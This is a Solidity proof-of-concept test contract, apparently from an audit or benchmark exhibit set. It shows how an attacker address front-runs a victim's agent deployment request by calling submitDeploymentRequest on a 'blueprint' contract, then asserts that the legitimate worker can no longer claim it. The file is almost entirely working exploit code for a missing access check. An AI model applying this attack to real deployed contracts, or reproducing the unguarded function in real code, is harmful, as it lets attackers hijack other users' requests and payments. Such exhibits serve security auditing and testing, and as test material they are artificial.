// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_149_L13_r1 is ExhibitHarness {
    address constant VICTIM = address(0xB0B);
    address constant ATTACKER = address(0xBAD);

    function _createRequest(bytes32 pid) private returns (bytes32) {
        vm.prank(VICTIM);
        return blueprint.createAgentWithToken(
            pid,
            "proposal",
            address(0),
            "https://app.crestal.network",
            address(mockToken)
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        blueprint.addPaymentAddress(address(mockToken));

        vm.prank(workerAddress);
        blueprint.setWorkerPublicKey(hex"1234");

        bytes32 pid1 = bytes32(uint256(1));
        bytes32 req1 = _createRequest(pid1);

        bytes memory data1 = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", pid1, req1
        );
        vm.prank(workerAddress);
        bool okBefore = _probe("submitDeploymentRequest", address(blueprint), data1);
        assertTrue(okBefore, "worker could not claim before attack");

        bytes32 pid2 = bytes32(uint256(2));
        bytes32 req2 = _createRequest(pid2);

        vm.prank(ATTACKER);
        bool accepted = blueprint.submitDeploymentRequest(pid2, req2);
        assertTrue(accepted, "attacker claim failed");

        bytes memory data2 = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", pid2, req2
        );
        vm.prank(workerAddress);
        bool okAfter = _probe("submitDeploymentRequest", address(blueprint), data2);
        assertFalse(okAfter, "operation still works");
    }
}
